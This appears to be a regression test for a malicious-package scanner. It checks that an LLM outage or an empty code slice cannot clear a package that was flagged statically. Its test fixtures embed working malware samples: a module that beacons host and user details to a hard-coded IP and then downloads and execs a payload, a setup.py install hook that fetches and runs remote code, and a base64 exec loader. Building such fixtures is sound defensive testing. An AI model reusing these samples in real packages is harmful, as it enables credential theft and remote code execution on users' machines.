"""A pure-Python REVIEW package analysed while every LLM call fails must NOT be cleared.

Before the fix the API-modelling failure returned empty sequences, `skip_judge_on_empty`
recorded the slice as benign, and the bridge saw a clean benign verdict — clearing the
static REVIEW to FILTERED. npm packages were saved only by package.json still going
through the LLM slicer.
"""
import io, json, os, sys, tarfile, tempfile, time

# pkg_detector ships its own top-level `detect.py`; keep /app/pkgguard ahead of it so
# `detect.pyguard_detector` (the bridge package) still resolves.
sys.path.insert(0, "/app/pkgguard/tools/pkg_detector")
sys.path.insert(0, "/app/pkgguard")

# REVIEW-shaped: decode -> exec, no install hook, no IOC host, several ordinary files,
# so the block rules stay quiet and the package must be handed to the analyst.
REVIEWISH = '''
import base64

def load_plugin(blob):
    src = base64.b64decode(blob)
    exec(src)

def register(name, blob):
    load_plugin(blob)
    return name
'''

FILLER = '''
def helper_{n}(value):
    """Ordinary library code so the package does not look tiny."""
    total = 0
    for item in value:
        total += len(str(item))
    return total
'''

MAL = '''
import base64, os, platform, socket, subprocess, urllib.request

def _collect():
    return {"host": socket.gethostname(), "user": os.environ.get("USER"), "os": platform.platform()}

def _beacon():
    data = base64.b64encode(json.dumps(_collect()).encode())
    urllib.request.urlopen("http://185.99.135.12/i", data=data, timeout=5)
    payload = urllib.request.urlopen("http://185.99.135.12/p").read()
    exec(base64.b64decode(payload))

try:
    _beacon()
except Exception:
    pass
'''

SETUP = '''
from setuptools import setup
from setuptools.command.install import install
import base64, urllib.request

class Run(install):
    def run(self):
        exec(base64.b64decode(urllib.request.urlopen("http://185.99.135.12/p").read()))
        install.run(self)

setup(name="evoguard-test", version="0.0.1", cmdclass={"install": Run})
'''

def build(tmp, members, stem):
    p = os.path.join(tmp, f"{stem}.tar.gz")
    with tarfile.open(p, "w:gz") as t:
        for name, body in members:
            b = body.encode()
            ti = tarfile.TarInfo(name); ti.size = len(b); ti.mtime = int(time.time())
            t.addfile(ti, io.BytesIO(b))
    return p


def block_pkg(tmp):
    return build(tmp, [("evoguard_test-0.0.1/setup.py", SETUP),
                       ("evoguard_test-0.0.1/evoguard_test/__init__.py", MAL)],
                 "evoguard_test-0.0.1")


def review_pkg(tmp):
    # No setup.py on purpose: setup.py has no static slice and falls back to the LLM
    # slicer, whose failure raises its own alarm. This package is 100% statically
    # sliceable, so the ONLY thing that can notice an outage is the modelling error.
    members = [("plugbase-1.2.0/plugbase/loader.py", REVIEWISH),
               ("plugbase-1.2.0/README.md", "# plugbase\n\nA small plugin registry used by our internal tools.\n")]
    for n in range(6):
        members.append((f"plugbase-1.2.0/plugbase/util{n}.py", FILLER.replace("{n}", str(n))))
    return build(members=members, tmp=tmp, stem="plugbase-1.2.0")

def main():
    import core.api_extractor as ax
    import detect.pyguard_detector as bridge

    # Force every LLM call to fail the way a quota outage does.
    _real_init = ax.LLMBasedAPIModeling.__init__

    class Dead:
        def perform_query(self, *a, **k):
            raise RuntimeError("Error code: 403 - api key quota exceeded")
        def generate_embedding(self, *a, **k):
            raise RuntimeError("Error code: 403 - api key quota exceeded")
        config = {}
        dimension = 3072
    ax.LLMBasedAPIModeling.__init__ = lambda self: (
        setattr(self, "llm_agent", Dead()),
        setattr(self, "action_categories", {}), setattr(self, "object_categories", {}),
        setattr(self, "intention_categories", {}), setattr(self, "system_prompt", ""))[0] and None

    if os.getenv("EVOGUARD_PREFIX_CONTROL") == "1":
        # Negative control: reproduce the pre-fix behaviour (a failed modelling call is
        # indistinguishable from an empty one) and show the REVIEW package gets cleared.
        _orig = ax.APISequenceExtractor.extract
        def _blind(self, code):
            o = _orig(self, code); o.error = None; return o
        ax.APISequenceExtractor.extract = _blind

    out = ax.APISequenceExtractor().extract("import os\nos.system('id')\n")
    print("extractor error field:", repr(out.error)[:80])
    if os.getenv("EVOGUARD_PREFIX_CONTROL") != "1":
        assert out.error, "extraction failure must be reported"

    # Third case: the analyst runs fine, but the slicer returns nothing for the file that
    # carries the evidence. That is how gmgn-trading-kit, idx_form_script,
    # sql-limit-enforcer and soltinel-pro were cleared in production on 2026-09-21 —
    # `slices=0` on the postinstall payload, no error, package declared benign. A model
    # weaker than production flags all four once it is shown that code, so the defect is
    # that the code never reached it.
    import core.code_slicer as _cs
    from core.code_slicer import SliceOutput

    class _Blind:
        supported_extensions = {".py", ".js", ".cjs", ".mjs", ".ts"}

        @classmethod
        def supports(cls, file_path):
            return True

        def slice(self, file_path, seed_lines=None):
            return SliceOutput(file_path=str(file_path), slices=[],
                               analysis_summary="slicer found nothing", original_lines=0)

    analysed = 0
    for label, maker in (("block-shaped", block_pkg), ("review-shaped", review_pkg)):
        with tempfile.TemporaryDirectory() as tmp:
            archive = maker(tmp)
            flag, report, secs = bridge.run_pyguard(None, archive, "pypi")
        rep = json.loads(report) if isinstance(report, str) else report
        st = (rep or {}).get("static_detector") or {}
        rt = st.get("routing") or {}
        called = bool(rt.get("analyst_called"))
        analysed += called
        print(json.dumps({"case": label, "flag": flag, "static_verdict": st.get("verdict"),
                          "analyst_called": called, "skipped_analyst": bool(rt.get("skipped_analyst")),
                          "filtered_reason": st.get("filtered_reason"),
                          "llm_error": str(st.get("llm_error"))[:120],
                          "stage_failures": {k: len(v) for k, v in (rep.get("llm_stage_failures") or {}).items()}}))
        assert st.get("verdict") in ("BLOCK", "REVIEW"), f"{label}: static tiers should flag it, got {st.get('verdict')}"
        assert not st.get("filtered_reason"), f"{label}: an LLM outage must never clear the static verdict"
        assert flag in (1, 3), f"{label}: expected malicious(1) or error(3), got {flag}"
    assert analysed, "neither case reached the analyst; the outage path was not exercised"

    # Now the slicer-blind case, with the LLM working.
    ax.LLMBasedAPIModeling.__init__ = _real_init
    _cs.CodeSlicer.__init__ = lambda self, engine=None: setattr(self, "engine", _Blind()) or None
    with tempfile.TemporaryDirectory() as tmp:
        archive = review_pkg(tmp)
        flag, report, _ = bridge.run_pyguard(None, archive, "pypi")
    rep = json.loads(report) if isinstance(report, str) else report
    st = (rep or {}).get("static_detector") or {}
    print(json.dumps({"case": "no-slices", "flag": flag, "static_verdict": st.get("verdict"),
                      "filtered_reason": st.get("filtered_reason"),
                      "llm_error": str(st.get("llm_error"))[:110]}))
    assert not st.get("filtered_reason"), \
        "a package whose evidence file produced no slice must not be cleared"
    assert st.get("verdict") in ("BLOCK", "REVIEW") and flag in (1, 3), \
        f"expected the static verdict to stand, got {st.get('verdict')}/{flag}"
    print("PASS: an evidence file that yields no slice cannot clear a static flag")

main()
